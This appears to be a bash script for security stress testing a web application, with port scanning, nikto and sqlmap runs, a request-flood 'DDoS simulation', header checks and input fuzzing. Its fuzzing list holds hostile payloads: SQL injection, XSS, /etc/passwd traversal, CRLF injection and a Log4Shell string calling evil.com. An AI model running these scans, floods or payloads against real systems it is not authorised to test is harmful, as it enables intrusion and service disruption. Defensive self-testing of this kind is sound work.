#!/bin/bash

# SECURITY STRESS TESTING SCRIPT
# Real-world attack simulation using common tools

echo "🔥 STARTING SECURITY STRESS TESTING"
echo "===================================="

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Configuration
TARGET_URL=${1:-"http://localhost:3000"}
REPORT_DIR="reports/stress-test-$(date +%s)"

echo -e "${BLUE}Target: $TARGET_URL${NC}"
echo -e "${BLUE}Report Directory: $REPORT_DIR${NC}"
echo ""

# Create report directory
mkdir -p "$REPORT_DIR"

# Function to check if command exists
command_exists() {
    command -v "$1" >/dev/null 2>&1
}

# Function to install missing tools
install_tools() {
    echo -e "${YELLOW}📦 Installing security testing tools...${NC}"
    
    # Install curl if not present
    if ! command_exists curl; then
        echo "Installing curl..."
        sudo apt-get update && sudo apt-get install -y curl
    fi
    
    # Install nmap if not present
    if ! command_exists nmap; then
        echo "Installing nmap..."
        sudo apt-get install -y nmap
    fi
    
    # Install nikto if not present
    if ! command_exists nikto; then
        echo "Installing nikto..."
        sudo apt-get install -y nikto
    fi
    
    # Install sqlmap if not present
    if ! command_exists sqlmap; then
        echo "Installing sqlmap..."
        sudo apt-get install -y sqlmap
    fi
    
    echo -e "${GREEN}✅ Tools installation complete${NC}"
}

# Test 1: Port Scanning
test_port_scanning() {
    echo -e "\n${BLUE}🔍 PORT SCANNING TEST${NC}"
    echo "---------------------"
    
    if command_exists nmap; then
        echo "Running nmap scan..."
        nmap -sS -O -p 1-1000 localhost > "$REPORT_DIR/nmap-scan.txt" 2>&1
        
        # Check for unnecessary open ports
        open_ports=$(nmap -p 1-1000 localhost | grep "open" | wc -l)
        if [ "$open_ports" -le 3 ]; then
            echo -e "${GREEN}✅ Port scanning: Minimal ports exposed ($open_ports)${NC}"
        else
            echo -e "${RED}❌ Port scanning: Too many ports open ($open_ports)${NC}"
        fi
    else
        echo -e "${YELLOW}⚠️  nmap not available, skipping port scan${NC}"
    fi
}

# Test 2: Web Vulnerability Scanning
test_web_vulnerabilities() {
    echo -e "\n${BLUE}🕷️  WEB VULNERABILITY SCANNING${NC}"
    echo "------------------------------"
    
    if command_exists nikto; then
        echo "Running nikto web vulnerability scan..."
        nikto -h "$TARGET_URL" -output "$REPORT_DIR/nikto-scan.txt" -Format txt
        
        # Check nikto results
        if grep -q "0 item(s) reported" "$REPORT_DIR/nikto-scan.txt"; then
            echo -e "${GREEN}✅ Web vulnerability scan: No issues found${NC}"
        else
            echo -e "${YELLOW}⚠️  Web vulnerability scan: Issues detected, check report${NC}"
        fi
    else
        echo -e "${YELLOW}⚠️  nikto not available, skipping web vulnerability scan${NC}"
    fi
}

# Test 3: SQL Injection Testing
test_sql_injection() {
    echo -e "\n${BLUE}🗄️  SQL INJECTION TESTING${NC}"
    echo "-------------------------"
    
    if command_exists sqlmap; then
        echo "Running sqlmap SQL injection test..."
        
        # Test login endpoint
        sqlmap -u "$TARGET_URL/api/auth/login" \
               --data="email=test&password=test" \
               --batch \
               --level=1 \
               --risk=1 \
               --output-dir="$REPORT_DIR/sqlmap" \
               > "$REPORT_DIR/sqlmap-results.txt" 2>&1
        
        if grep -q "all tested parameters do not appear to be injectable" "$REPORT_DIR/sqlmap-results.txt"; then
            echo -e "${GREEN}✅ SQL injection test: No vulnerabilities found${NC}"
        else
            echo -e "${RED}❌ SQL injection test: Potential vulnerabilities detected${NC}"
        fi
    else
        echo -e "${YELLOW}⚠️  sqlmap not available, skipping SQL injection test${NC}"
    fi
}

# Test 4: Rate Limiting Stress Test
test_rate_limiting() {
    echo -e "\n${BLUE}⚡ RATE LIMITING STRESS TEST${NC}"
    echo "---------------------------"
    
    echo "Sending 100 rapid requests..."
    
    # Send 100 requests in parallel
    for i in {1..100}; do
        curl -s -o /dev/null -w "%{http_code}\n" "$TARGET_URL/api/test" &
    done > "$REPORT_DIR/rate-limit-test.txt"
    
    wait # Wait for all background jobs to complete
    
    # Count rate limited responses (429)
    rate_limited=$(grep -c "429" "$REPORT_DIR/rate-limit-test.txt" 2>/dev/null || echo "0")
    total_requests=$(wc -l < "$REPORT_DIR/rate-limit-test.txt")
    
    if [ "$rate_limited" -gt 0 ]; then
        echo -e "${GREEN}✅ Rate limiting: $rate_limited/$total_requests requests rate limited${NC}"
    else
        echo -e "${RED}❌ Rate limiting: No rate limiting detected${NC}"
    fi
}

# Test 5: DDoS Simulation
test_ddos_protection() {
    echo -e "\n${BLUE}💥 DDOS PROTECTION TEST${NC}"
    echo "-----------------------"
    
    echo "Simulating DDoS attack with 500 concurrent requests..."
    
    # Create a temporary script for concurrent requests
    cat > "$REPORT_DIR/ddos-test.sh" << 'EOF'
#!/bin/bash
for i in {1..10}; do
    curl -s -o /dev/null -w "%{http_code} %{time_total}\n" "$1" &
done
wait
EOF
    
    chmod +x "$REPORT_DIR/ddos-test.sh"
    
    # Run 50 instances of the script (500 total requests)
    for i in {1..50}; do
        "$REPORT_DIR/ddos-test.sh" "$TARGET_URL/api/test" >> "$REPORT_DIR/ddos-results.txt" &
    done
    
    wait
    
    # Analyze results
    avg_response_time=$(awk '{sum+=$2; count++} END {print sum/count}' "$REPORT_DIR/ddos-results.txt")
    error_count=$(grep -c "000\|50[0-9]" "$REPORT_DIR/ddos-results.txt" 2>/dev/null || echo "0")
    
    echo -e "${BLUE}Average response time: ${avg_response_time}s${NC}"
    echo -e "${BLUE}Error responses: $error_count${NC}"
    
    if (( $(echo "$avg_response_time < 5.0" | bc -l) )) && [ "$error_count" -lt 50 ]; then
        echo -e "${GREEN}✅ DDoS protection: Server remained stable${NC}"
    else
        echo -e "${YELLOW}⚠️  DDoS protection: Server showed stress signs${NC}"
    fi
}

# Test 6: SSL/TLS Security
test_ssl_security() {
    echo -e "\n${BLUE}🔒 SSL/TLS SECURITY TEST${NC}"
    echo "-----------------------"
    
    if [[ "$TARGET_URL" == https* ]]; then
        echo "Testing SSL/TLS configuration..."
        
        # Test SSL certificate
        ssl_info=$(curl -vI "$TARGET_URL" 2>&1 | grep -E "(SSL|TLS|certificate)")
        echo "$ssl_info" > "$REPORT_DIR/ssl-test.txt"
        
        # Check for strong ciphers
        if echo "$ssl_info" | grep -q "TLSv1.2\|TLSv1.3"; then
            echo -e "${GREEN}✅ SSL/TLS: Strong protocol version detected${NC}"
        else
            echo -e "${RED}❌ SSL/TLS: Weak or no TLS detected${NC}"
        fi
    else
        echo -e "${YELLOW}⚠️  SSL/TLS: Target is not HTTPS, skipping SSL test${NC}"
    fi
}

# Test 7: Security Headers Validation
test_security_headers() {
    echo -e "\n${BLUE}🛡️  SECURITY HEADERS TEST${NC}"
    echo "-------------------------"
    
    echo "Checking security headers..."
    
    headers=$(curl -I -s "$TARGET_URL" | tr -d '\r')
    echo "$headers" > "$REPORT_DIR/headers-test.txt"
    
    # Required security headers
    declare -A required_headers=(
        ["X-Frame-Options"]="Clickjacking protection"
        ["X-Content-Type-Options"]="MIME type sniffing protection"
        ["X-XSS-Protection"]="XSS protection"
        ["Content-Security-Policy"]="Content Security Policy"
        ["Strict-Transport-Security"]="HTTPS enforcement"
    )
    
    missing_headers=0
    for header in "${!required_headers[@]}"; do
        if echo "$headers" | grep -qi "$header"; then
            echo -e "${GREEN}✅ $header: Present${NC}"
        else
            echo -e "${RED}❌ $header: Missing (${required_headers[$header]})${NC}"
            ((missing_headers++))
        fi
    done
    
    if [ "$missing_headers" -eq 0 ]; then
        echo -e "${GREEN}✅ Security headers: All required headers present${NC}"
    else
        echo -e "${RED}❌ Security headers: $missing_headers headers missing${NC}"
    fi
}

# Test 8: Input Validation Fuzzing
test_input_fuzzing() {
    echo -e "\n${BLUE}🎯 INPUT VALIDATION FUZZING${NC}"
    echo "---------------------------"
    
    echo "Testing input validation with malicious payloads..."
    
    # Malicious payloads
    payloads=(
        "'; DROP TABLE users; --"
        "<script>alert('XSS')</script>"
        "../../../etc/passwd"
        "\${jndi:ldap://evil.com/a}"
        "{{7*7}}"
        "%0d%0aSet-Cookie:%20malicious=true"
    )
    
    passed_tests=0
    total_tests=${#payloads[@]}
    
    for payload in "${payloads[@]}"; do
        response=$(curl -s -X POST \
                       -H "Content-Type: application/json" \
                       -d "{\"input\":\"$payload\"}" \
                       -w "%{http_code}" \
                       "$TARGET_URL/api/test" 2>/dev/null)
        
        # Extract status code (last 3 characters)
        status_code="${response: -3}"
        
        if [ "$status_code" != "500" ] && [ "$status_code" != "200" ]; then
            echo -e "${GREEN}✅ Payload blocked: ${payload:0:30}...${NC}"
            ((passed_tests++))
        else
            echo -e "${RED}❌ Payload accepted: ${payload:0:30}...${NC}"
        fi
    done
    
    echo -e "${BLUE}Input validation score: $passed_tests/$total_tests${NC}"
}

# Generate final report
generate_final_report() {
    echo -e "\n${BLUE}📊 GENERATING FINAL REPORT${NC}"
    echo "==========================="
    
    cat > "$REPORT_DIR/final-report.md" << EOF
# Security Stress Test Report

**Target:** $TARGET_URL  
**Date:** $(date)  
**Report Directory:** $REPORT_DIR

## Test Results Summary

### Tests Performed:
- Port Scanning
- Web Vulnerability Scanning  
- SQL Injection Testing
- Rate Limiting Stress Test
- DDoS Protection Test
- SSL/TLS Security Test
- Security Headers Validation
- Input Validation Fuzzing

### Detailed Results:
See individual test files in this directory for detailed results.

### Recommendations:
1. Review any failed tests immediately
2. Implement missing security headers
3. Ensure rate limiting is properly configured
4. Verify SSL/TLS configuration for production

### Files Generated:
- nmap-scan.txt - Port scanning results
- nikto-scan.txt - Web vulnerability scan
- sqlmap-results.txt - SQL injection test results
- rate-limit-test.txt - Rate limiting test data
- ddos-results.txt - DDoS simulation results
- ssl-test.txt - SSL/TLS configuration
- headers-test.txt - Security headers analysis

EOF

    echo -e "${GREEN}✅ Final report generated: $REPORT_DIR/final-report.md${NC}"
}

# Main execution
main() {
    # Check if tools need to be installed
    if ! command_exists curl || ! command_exists nmap; then
        install_tools
    fi
    
    # Run all tests
    test_port_scanning
    test_web_vulnerabilities
    test_sql_injection
    test_rate_limiting
    test_ddos_protection
    test_ssl_security
    test_security_headers
    test_input_fuzzing
    
    # Generate final report
    generate_final_report
    
    echo -e "\n${GREEN}🎉 SECURITY STRESS TESTING COMPLETE${NC}"
    echo -e "${BLUE}Check the report directory for detailed results: $REPORT_DIR${NC}"
}

# Run main function
main "$@"